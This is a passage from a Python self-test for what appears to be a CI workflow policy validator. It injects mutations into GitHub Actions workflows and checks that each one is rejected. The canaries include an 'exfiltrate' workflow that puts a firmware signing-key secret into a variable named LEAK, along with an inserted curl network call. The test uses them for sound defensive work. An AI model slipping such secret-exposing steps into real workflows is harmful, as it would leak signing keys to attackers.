        ("bench-environment", "bench-acceptance.yml",
         "    permissions:\n      contents: read\n    steps:\n",
         "    permissions:\n      contents: read\n    environment: firmware-signing\n    steps:\n",
         "protected Environment inventory drift"),
        ("bench-third-action", "bench-acceptance.yml",
         "      - name: Materialize inert report input\n",
         "      - name: Unexpected third-party action\n"
         "        uses: example/action@0123456789abcdef0123456789abcdef01234567\n"
         "      - name: Materialize inert report input\n",
         "action inventory drift"),
        ("bench-python-socket", "bench-acceptance.yml", "          umask 077\n",
         "          umask 077\n          python3 -c 'import socket'\n",
         "run blocks must match"),
        ("bench-extra-run-step", "bench-acceptance.yml",
         "      - name: Materialize inert report input\n",
         "      - name: Extra run\n        run: true\n"
         "      - name: Materialize inert report input\n",
         "step inventory must be exact"),
        ("bench-extra-job", "bench-acceptance.yml", "jobs:\n",
         "jobs:\n  contact-device:\n    runs-on: ubuntu-26.04\n    timeout-minutes: 1\n    steps:\n      - run: true\n",
         "job inventory drift"),
        ("bench-local-producer", "bench-acceptance.yml", "      report-json:\n",
         "      report-body:\n", "trigger schema drift"),
        ("bench-artifact-hash", "bench-acceptance.yml",
         '--expect-artifact-sha256 "$EXPECTED_ARTIFACT_SHA256"',
         '--expect-artifact-sha256 "$EXPECTED_SHA"', "run blocks must match"),
        ("bench-target-bind", "bench-acceptance.yml",
         '--expect-target "$EXPECTED_TARGET"', '--expect-target "esp32s3"',
         "run blocks must match"),
        ("bench-upload-name", "bench-acceptance.yml",
         "name: bench-acceptance-report-${{ github.run_id }}-${{ inputs.expected-source-sha }}",
         "name: bench-acceptance-report", "run ID, source SHA"),
        ("bench-upload-path", "bench-acceptance.yml",
         "path: ${{ runner.temp }}/bench-acceptance/report.json",
         "path: _bench-input/report.json", "exact validated path"),
        ("bench-upload-digest", "bench-acceptance.yml",
         "ARTIFACT_DIGEST: ${{ steps.upload-report.outputs.artifact-digest }}",
         "ARTIFACT_DIGEST: missing", "artifact ID/digest"),
        ("bench-report-digest", "bench-acceptance.yml",
         "REPORT_SHA256: ${{ steps.validate-report.outputs.report-sha256 }}",
         "REPORT_SHA256: missing", "artifact ID/digest"),
        ("bench-post-validation-mutation", "bench-acceptance.yml",
         "          printf 'report-sha256=%s\\n' \"$report_sha256\" >> \"$GITHUB_OUTPUT\"\n",
         "          printf 'report-sha256=%s\\n' \"$report_sha256\" >> \"$GITHUB_OUTPUT\"\n"
         "          cp scripts/check-bench-acceptance.py \"$REPORT_PATH\"\n",
         "run blocks must match"),
        ("bench-download-consumer", "bench-acceptance.yml",
         "uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a",
         "uses: actions/download-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a",
         "action inventory drift"),
        ("bench-hardware-network", "bench-acceptance.yml", "          umask 077\n",
         "          umask 077\n          curl https://device.invalid/status\n",
         "run blocks must match"),
    ]
    for name, filename, old, new, expected in mutations:
        with tempfile.TemporaryDirectory(prefix=f"workflow-policy-{name}-") as directory:
            fixture = Path(directory)
            shutil.copytree(root / ".github/workflows", fixture / ".github/workflows")
            replace_once(fixture / ".github/workflows" / filename, old, new)
            try:
                validate(fixture)
            except PolicyError as exc:
                require(expected in str(exc),
                        f"self-test {name} failed for the wrong reason: {exc}")
            else:
                raise PolicyError(f"self-test accepted mutation: {name}")

    with tempfile.TemporaryDirectory(prefix="workflow-policy-renovate-bump-") as directory:
        fixture = Path(directory)
        shutil.copytree(root / ".github/workflows", fixture / ".github/workflows")
        replace_once(
            fixture / ".github/workflows/renovate.yaml",
            current_renovate_action,
            "renovatebot/github-action@0123456789abcdef0123456789abcdef01234567",
        )
        validate(fixture)

    # Move the real local Pages assembly/bind block after the real Actions artifact upload.  This
    # is an order mutation, not a deleted-token canary: all stages remain present and only their
    # external-publication ordering must make the policy red.
    with tempfile.TemporaryDirectory(prefix="workflow-policy-pages-after-upload-") as directory:
        fixture = Path(directory)
        shutil.copytree(root / ".github/workflows", fixture / ".github/workflows")
        workflow = fixture / ".github/workflows/build.yml"
        text = workflow.read_text(encoding="utf-8")
        pages_start = text.index(
            "      - name: Assemble local Pages candidate before any publication\n"
        )
        pages_end = text.index(
            "      - name: Revalidate current Release candidate immediately before signed artifact upload\n",
            pages_start,
        )
        pages_block = text[pages_start:pages_end]
        text = text[:pages_start] + text[pages_end:]
        late_at = text.index(
            "      - name: Revalidate current Release candidate immediately before Release mutation\n"
        )
        workflow.write_text(text[:late_at] + pages_block + text[late_at:], encoding="utf-8")
        try:
            validate(fixture)
        except PolicyError as exc:
            require(
                "must precede signed upload and draft creation" in str(exc),
                f"self-test Pages-after-upload failed for the wrong reason: {exc}",
            )
        else:
            raise PolicyError("self-test accepted local Pages bind after signed upload")

    # A valid flow-style action is admitted and still participates in the exact inventory.
    with tempfile.TemporaryDirectory(prefix="workflow-policy-flow-positive-") as directory:
        fixture = Path(directory)
        shutil.copytree(root / ".github/workflows", fixture / ".github/workflows")
        replace_once(fixture / ".github/workflows/build.yml",
            "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n"
            "        with:\n          # select-release-version.sh reads tag ancestry, so it needs the full history.\n          fetch-depth: 0",
            "      - {uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1, with: {fetch-depth: 0}}")
        validate(fixture)

    with tempfile.TemporaryDirectory(prefix="workflow-policy-extra-workflow-") as directory:
        fixture = Path(directory)
        shutil.copytree(root / ".github/workflows", fixture / ".github/workflows")
        (fixture / ".github/workflows/exfiltrate.yml").write_text(
            "name: exfiltrate\non: push\npermissions:\n  contents: write\njobs:\n"
            "  exfiltrate:\n    runs-on: ubuntu-26.04\n    timeout-minutes: 1\n"
            "    permissions:\n      contents: write\n    environment: firmware-signing\n"
            "    steps:\n      - run: true\n        env:\n"
            "          LEAK: ${{ secrets.OTA_SIGNING_KEY }}\n",
            encoding="utf-8",
        )
        try:
            validate(fixture)
        except PolicyError as exc:
            require(
                "workflow file inventory drift" in str(exc),
                f"extra-workflow self-test failed for the wrong reason: {exc}",
            )
        else:
            raise PolicyError("self-test accepted an unreviewed workflow")

    # Model the final two-command draft-publication edge.  The static validator above requires
    # this exact adjacency in the real job; here a selector exit representing an advanced main
    # must stop the shell before the fake PATCH client can leave a marker.
    with tempfile.TemporaryDirectory(prefix="workflow-policy-patch-toctou-") as directory:
        fixture = Path(directory)
        (fixture / "scripts").mkdir()
        fakebin = fixture / "fakebin"
        fakebin.mkdir()
        marker = fixture / "patch-reached"
        selector = fixture / "scripts" / "select-release-version.sh"
        selector.write_text("#!/usr/bin/env bash\nexit 23\n", encoding="utf-8")
        gh = fakebin / "gh"
        gh.write_text(
            "#!/usr/bin/env bash\nprintf reached > \"$PATCH_MARKER\"\n",
            encoding="utf-8",
        )
        selector.chmod(0o755)
        gh.chmod(0o755)
        environment = os.environ.copy()
        environment.update(
            {
                "PATH": f"{fakebin}:{environment.get('PATH', '')}",
                "PATCH_MARKER": str(marker),
                "SOURCE_SHA": "0" * 40,
                "DISPLAY_VERSION": "1.2.3",
                "GITHUB_REPOSITORY": "owner/repo",
                "release_id": "1",
            }
        )
        result = subprocess.run(
            [
                "bash",
                "-c",
                "set -euo pipefail\n"
                "./scripts/select-release-version.sh --require-release-candidate "
                '"$SOURCE_SHA" "$DISPLAY_VERSION"\n'
                'gh api --method PATCH "repos/$GITHUB_REPOSITORY/releases/$release_id"',
            ],
            cwd=fixture,
            env=environment,
            check=False,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        require(result.returncode == 23, "TOCTOU selector failure was not propagated")
        require(not marker.exists(), "draft PATCH was reached after current main advanced")


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--root", type=Path, default=Path(__file__).resolve().parent.parent)
    parser.add_argument("--self-test", action="store_true")
    args = parser.parse_args()
    try:
        if args.self_test:
            self_test(args.root.resolve())
        else:
            validate(args.root.resolve())
    except (OSError, UnicodeError, PolicyError) as exc:
        print(f"workflow-policy: {exc}", file=sys.stderr)
        return 1
    print(f"workflow-policy: PASS ({len(workflow_files(args.root.resolve()))} workflows"
          + (", mutation canaries" if args.self_test else "") + ")")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
